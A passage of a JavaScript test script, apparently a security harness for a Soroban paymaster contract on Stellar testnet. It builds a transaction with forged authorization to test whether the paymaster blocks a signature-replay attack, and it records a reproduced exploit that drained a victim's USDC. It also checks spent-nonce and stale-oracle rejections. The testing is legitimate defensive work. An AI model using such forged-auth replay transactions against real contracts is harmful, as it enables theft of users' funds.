    nativeToScVal(100_000n, { type: "i128" }),
    nativeToScVal(expX1, { type: "u32" }),
    nativeToScVal(0n, { type: "u64" }),
    new Address(TARGET_ID).toScVal(),
    xdr.ScVal.scvBytes(TARGET_WASM_HASH),
    xdr.ScVal.scvSymbol("ping"),
    xdr.ScVal.scvVec(pingArgs),
    nativeToScVal(900n, { type: "u64" }),
  );
  const tbAttackAcct = await server.getAccount(relayerKp.publicKey());
  const tbAttackTx = new TransactionBuilder(tbAttackAcct, { fee: "1000000", networkPassphrase: NET_PASS })
    .addOperation(Operation.invokeHostFunction({ func: tbAttackCall.body.invokeHostFunctionOp.hostFunction, auth: [tbForgedForB] }))
    .setTimeout(60)
    .build();
  const tbAttackSim = await server.simulateTransaction(tbAttackTx);
  const tbBlocked = rpc.Api.isSimulationError(tbAttackSim);
  console.log(`X1 DEFENSE on tollbox-paymaster: ${tbBlocked ? "BLOCKED!" : "UNEXPECTED PASS!"} | error=${tbBlocked ? tbAttackSim.error.slice(0, 160) : "none"}`);

  results.attack1_oz1080Replay = {
    victimA: victimA.publicKey(),
    victimB: victimB.publicKey(),
    sharedSigner: sharedSigner.publicKey(),
    reproExploitTx: exploitSent.hash,
    reproExploitExplorer: `${EXPLORER}/tx/${exploitSent.hash}`,
    reproExploitStatus: exploitFinal.status,
    victimBUsdcBefore: victimBBefore.toString(),
    victimBUsdcAfter: victimBAfter.toString(),
    victimBDrained: (victimBBefore - victimBAfter).toString(),
    tollboxBlocked: tbBlocked,
    tollboxError: tbBlocked ? tbAttackSim.error : null,
  };

  // ---------------- X2: Spent Nonce & X3: Stale Oracle ----------------
  console.log("\n=== [X2/X3] Testing Spent Nonce & Stale Oracle on live Testnet ===");
  const checkSimErr = async (op) => {
    const a = await server.getAccount(relayerKp.publicKey());
    const tx = new TransactionBuilder(a, { fee: "1000000", networkPassphrase: NET_PASS })
      .addOperation(op)
      .setTimeout(60)
      .build();
    const s = await server.simulateTransaction(tx);
    return rpc.Api.isSimulationError(s) ? s.error : "UNEXPECTED_OK";
  };
  const spentNonceErr = await checkSimErr(
    new Contract(PAYMASTER_ID).call(
      "relay_with_fee",
      new Address(edAcct.contractId).toScVal(),
      new Address(USDC_ID).toScVal(),
      new Address(relayerKp.publicKey()).toScVal(),
      nativeToScVal(20_000n, { type: "i128" }),
      nativeToScVal(100_000n, { type: "i128" }),
      nativeToScVal(latestX1.sequence + 100, { type: "u32" }),
      nativeToScVal(0n, { type: "u64" }), // already spent!
      new Address(TARGET_ID).toScVal(),
      xdr.ScVal.scvBytes(TARGET_WASM_HASH),
      xdr.ScVal.scvSymbol("ping"),
      xdr.ScVal.scvVec(pingArgs),
      nativeToScVal(900n, { type: "u64" }),
    ),
  );
  const staleOracleErr = await checkSimErr(
    new Contract(PAYMASTER_ID).call(
      "quote_fee",
      new Address(USDC_ID).toScVal(),
      nativeToScVal(20_000n, { type: "i128" }),
      nativeToScVal(1n, { type: "u64" }), // tighter than Reflector's 300s cadence!
    ),
  );
  console.log(`X2 Spent Nonce error: ${spentNonceErr.slice(0, 120)}`);
  console.log(`X3 Stale Oracle error: ${staleOracleErr.slice(0, 120)}`);
  results.attack2_spentNonce = { error: spentNonceErr };
  results.attack3_staleOracle = { error: staleOracleErr };

  const relayerUsdcEnd = await usdcBalance(relayerKp.publicKey());
  results.relayerUsdcEnd = relayerUsdcEnd.toString();

  fs.writeFileSync(OUT_FILE, JSON.stringify(results, (_, v) => typeof v === "bigint" ? v.toString() : v, 2) + "\n");
  console.log(`\nALL SPIKES RECORDED -> ${OUT_FILE}`);
  void deployerKp;
  void muxW;
}

main().catch((err) => {
  console.error("Spike failed:", err);
  process.exit(1);
});
